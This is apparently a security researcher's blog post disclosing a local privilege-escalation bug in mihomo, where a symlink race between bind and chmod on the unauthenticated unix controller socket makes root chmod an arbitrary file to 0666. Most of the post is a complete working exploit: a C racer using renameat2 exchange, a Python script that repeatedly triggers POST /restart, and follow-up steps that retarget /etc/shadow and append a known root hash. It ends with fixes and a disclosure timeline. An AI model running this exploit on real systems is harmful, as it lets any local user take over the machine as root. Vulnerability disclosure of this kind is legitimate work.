---
date: 2026-12-08
category:
  - Security Research
tag:
  - 漏洞分析
  - mihomo
---

# mihomo: symlink race in external-controller-unix

This one is local. My agent-based audit framework flagged the `unlink`, `bind`, `chmod` sequence in `startUnix` as a path-based race, and I built the exploit to confirm it. If `external-controller-unix` is enabled, any user on the box can talk to the socket. It is created with an empty secret and mode 0666, and it exposes `POST /restart`, which re-runs the process and rebuilds the socket. The rebuild does `unlink`, `bind`, then `chmod(path, 0666)`. Because the chmod works on the path instead of the bound fd, a symlink swapped in between bind and chmod makes root chmod whatever the symlink points at.

The result is a world-writable `/etc/shadow` or `/etc/sudoers.d` file, and root from there.

## Root cause

`hub/route/server.go`, `startUnix()`:

```go
_ = syscall.Unlink(addr)
l, err := lc.Listen(context.Background(), "unix", addr)
...
_ = os.Chmod(addr, 0o666)
Handler: router(cfg.IsDebug, "", cfg.DohServer, cfg.Cors)
```

Three things add up:

- The path comes from config and never passes `C.Path.IsSafePath`, unlike the cert, key, ECH and provider paths.
- `os.Chmod` resolves the path again and follows symlinks, so anything sitting at that path when chmod runs gets its target modified.
- The unix endpoint is built with `secret: ""` and mode 0666, so no credentials are needed to call it.

`hub/route/restart.go` handles `POST /restart` by shutting the process down and re-executing it. Each restart calls `startUnix()` again, which gives us as many race attempts as we want.

## How the race works

```
attacker                      mihomo (root)
   |                             |
   |  POST /restart (unix 0666)  |
   | --------------------------> |  unlink(addr)
   |                             |  bind(addr)      <- socket exists
   |  renameat2(EXCHANGE)        |
   |  addr <-> symlink(target)   |  chmod(addr)     <- follows the symlink
   |                             |  => chmod(target, 0666)
```

`renameat2(RENAME_EXCHANGE)` swaps the two paths atomically, so the window between `bind` and `chmod` only needs the exchange to land inside it. Two racer processes are enough in practice; the original testing won in 2 to 11 restarts.

## Setup

mihomo v1.19.34 running as root. A container works fine, and so does a systemd unit.

`/etc/mihomo/config.yaml`:

```yaml
mixed-port: 7890
allow-lan: false
external-controller: 127.0.0.1:9090
secret: "tcp-controller-only"
external-controller-unix: /tmp/mihomo-race/mihomo.sock
```

The `secret` above only covers the TCP controller. The unix endpoint ignores it.

Target file for the test:

```bash
sudo mkdir -p /root/victim-dir
sudo sh -c 'echo root-only > /root/victim-dir/victim'
sudo chown root:root /root/victim-dir/victim
sudo chmod 0644 /root/victim-dir/victim
```

## Exploit

### racer.c

```c
#define _GNU_SOURCE
#include <fcntl.h>
#include <linux/fs.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <unistd.h>

static void keep_symlink(const char *linkpath, const char *target) {
    struct stat st;
    if (lstat(linkpath, &st) == 0) {
        if (S_ISLNK(st.st_mode))
            return;
        unlink(linkpath);
    }
    symlink(target, linkpath);
}

int main(int argc, char **argv) {
    if (argc < 4) {
        fprintf(stderr, "usage: %s <socket-path> <swap-path> <target>\n", argv[0]);
        return 1;
    }
    for (;;) {
        keep_symlink(argv[2], argv[3]);
        syscall(SYS_renameat2, AT_FDCWD, argv[1], AT_FDCWD, argv[2], RENAME_EXCHANGE);
    }
}
```

```bash
gcc -O2 -o racer racer.c
```

### exploit.py

```python
#!/usr/bin/env python3
"""mihomo <= 1.19.34 external-controller-unix symlink race.

Usage: sudo -u nobody python3 exploit.py
"""
import os
import socket
import stat
import subprocess
import sys
import time

SOCK = "/tmp/mihomo-race/mihomo.sock"
SWAP = "/tmp/mihomo-race/swap"
TARGET = "/root/victim-dir/victim"
RACER = "./racer"


def restart() -> None:
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(1.0)
    try:
        s.connect(SOCK)
        s.sendall(
            b"POST /restart HTTP/1.1\r\n"
            b"Host: localhost\r\n"
            b"Content-Length: 0\r\n"
            b"Connection: close\r\n\r\n"
        )
        try:
            s.recv(64)
        except OSError:
            pass
    except OSError:
        pass
    finally:
        s.close()


def target_mode():
    try:
        return stat.S_IMODE(os.stat(TARGET).st_mode)
    except FileNotFoundError:
        return None


def main() -> None:
    racers = [
        subprocess.Popen([RACER, SOCK, SWAP, TARGET]),
        subprocess.Popen([RACER, SOCK, SWAP, TARGET]),
    ]
    try:
        for i in range(1, 2001):
            restart()
            mode = target_mode()
            if i % 20 == 0:
                print(f"[{i}] mode = {oct(mode) if mode is not None else None}")
            if mode == 0o666:
                print(f"[+] WIN at iteration {i}: {TARGET} is now 0666")
                break
            time.sleep(0.005)
    finally:
        for p in racers:
            p.terminate()


if __name__ == "__main__":
    main()
```

### Running it

```bash
mkdir -p /tmp/mihomo-race
chmod 0777 /tmp/mihomo-race

# root starts mihomo
sudo ./mihomo -d /etc/mihomo &

# the unprivileged user runs the exploit
python3 exploit.py
```

When it wins:

```bash
stat -c '%a %U %G' /root/victim-dir/victim
# 666 root root
```

## From 0666 to root

Point `TARGET` at `/etc/shadow` instead. Once chmod lands, append a root line with a hash you know:

```bash
echo 'root:$6$...:19000:0:99999:7:::' >> /etc/shadow
su root
```

`/etc/passwd`, cron jobs, systemd units and SSH keys work the same way. A remote operator who has the TCP controller secret can hit the same code path, so the admin API doubles as a root file primitive.

## Fix

1. Validate the unix controller path with `C.Path.IsSafePath`, or refuse absolute paths outside the config home.
2. Do not `unlink` an arbitrary path. Check with `lstat` first and only remove a stale socket owned by the process.
3. Create the parent directory as 0700.
4. Replace `os.Chmod(addr, 0666)` with `fchmod` on the bound listener fd. Use 0660 or 0600 with a dedicated group.
5. The unix endpoint should not be unauthenticated in the first place.

## Timeline

- 2026-11-25: reported to the maintainers privately
- 2026-12-03: CVE requested from MITRE CNA-LR
- 2026-12-08: publication requested on the CVE List

The CVE number will be added here once it is assigned.

## References

- `hub/route/server.go` (`startUnix`)
- `hub/route/restart.go` (`POST /restart`)
